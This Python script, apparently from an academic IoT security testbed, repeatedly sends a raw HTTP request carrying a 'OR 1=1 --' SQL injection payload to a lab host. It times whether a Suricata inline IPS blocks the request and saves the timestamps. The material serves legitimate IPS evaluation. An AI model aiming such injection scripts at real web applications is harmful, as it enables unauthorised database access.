#!/usr/bin/env python3
"""
Edge IoT Security Evaluation Framework
Experiment: EXP05 - HTTP SQL Injection (SQLi) Exploitation
Author: Bryan E. Cisneros Andrade
Description: Automated multi-run script utilizing low-level socket emulation 
             to inject structured SQL escape sequences within HTTP parameters, 
             evaluating perimeter signature matching performance under injection vectors.
"""

import socket
import time
import os
from datetime import datetime

TARGET_IP = "192.168.57.30"
TARGET_PORT = 5000
ITERACIONES = 10

def build_http_sqli():
    # Low-level manual construction of an HTTP GET request containing an SQL Injection payload
    uri = "/api/v1/users?id=1'%20OR%201=1%20--"

    req = (
        f"GET {uri} HTTP/1.1\r\n"
        f"Host: {TARGET_IP}:{TARGET_PORT}\r\n"
        f"User-Agent: Kali-Attacker-SQLi-Engine\r\n"
        f"Accept: */*\r\n"
        f"Connection: close\r\n\r\n"
    )
    return req.encode('utf-8')

def launch_sqli_attack(iter_num):
    packet = build_http_sqli()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(2.0)

    timestamp_str = None

    try:
        s.connect((TARGET_IP, TARGET_PORT))

        # CRITICAL METRIC SYNC: Capture exact injection timestamp prior to inline IPS enforcement
        start_time = datetime.now()
        timestamp_str = start_time.strftime('%Y-%m-%d %H:%M:%S.%f')[:-3]

        s.sendall(packet)
        
        # Force packet reading loop (blocking action triggers a timeout when IPS drops transit frames)
        s.recv(1024)  
        print(f"[+] [{iter_num}/10] HTTP SQL Injection transmitted (Full Stream Passed). Timestamp: {timestamp_str}")
        s.close()
        return timestamp_str
    except Exception as e:
        # OPTIMIZED MITIGATION CAPTURE: If packet was dispatched but timed out due to IPS enforcement, preserve timestamp
        if timestamp_str:
            print(f"[+] [{iter_num}/10] Attack Mitigated by inline IPS (Timeout Detected). Timestamp Saved: {timestamp_str}")
            s.close()
            return timestamp_str
        else:
            print(f"[-] [{iter_num}/10] Network or infrastructure exception prior to dispatch: {e}")
            s.close()
            return None

if __name__ == "__main__":
    print("============================================================")
    print("AUTOMATED MULTI-RUN EXECUTION - EXP05 (HTTP SQL INJECTION)")
    print("============================================================")

    timestamps = []

    for i in range(1, ITERACIONES + 1):
        ts = launch_sqli_attack(i)
        if ts:
            timestamps.append(ts)
        if i < ITERACIONES:
            print("[*] Waiting 12 seconds for Suricata engine state reset...")
            time.sleep(12)

    # PERSISTENT STORAGE MANAGEMENT: Serialize telemetry indices locally on the node filesystem first
    local_dir = "/home/vagrant/laboratorio_metricas"
    local_file = f"{local_dir}/timestamps_kali.txt"

    with open(local_file, "w") as f:
        for ts in timestamps:
            f.write(f"{ts}\n")

    # Secure creation of the deployment target directory and synchronization via privileged copy execution
    os.system("sudo mkdir -p /vagrant/evidencias/ataque_5")
    os.system(f"sudo cp {local_file} /vagrant/evidencias/ataque_5/timestamps_kali.txt")

    print("============================================================")
    print("[+] Experiment EXP05 completed. Standardized dataset exported successfully.")
    print("============================================================")